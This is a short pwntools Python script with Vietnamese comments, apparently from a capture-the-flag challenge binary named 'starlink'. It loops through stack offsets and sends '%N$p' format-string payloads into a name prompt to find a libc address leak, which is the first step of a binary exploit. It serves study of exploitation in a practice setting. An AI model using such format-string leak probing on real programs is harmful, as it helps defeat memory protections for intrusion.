from pwn import *

context.log_level = 'error' # Chuyển lại thành error hoặc info để dễ nhìn kết quả

for i in range(1, 40):
    try:
        p = process(['./ld-linux-x86-64.so.2', './starlink'], env={"LD_PRELOAD": "./libc.so.6"})
        
        # 1. Điền mô tả (Chờ chữ 'store \n' thay vì '>')
        p.sendlineafter(b"store \n", b"A")
        
        # 2. Điền số yêu thích
        p.sendlineafter(b"number ?\n", b"1")
        
        # 3. Điền secret word
        p.sendlineafter(b"word\n", b"A")
        
        # 4. Gửi payload format string vào phần name
        p.sendafter(b"name ?\n", f"%{i}$p".encode())
        
        # Nhận kết quả
        p.recvuntil(b"welcome ")
        leak = p.recvline().strip().decode()
        
        # Nếu nó in ra một địa chỉ giống libc
        if leak.startswith('0x7') or leak.startswith('0x73'):
            print(f"[+] Found potential Libc leak at offset {i}: {leak}")
            
        p.close()
    except EOFError:
        pass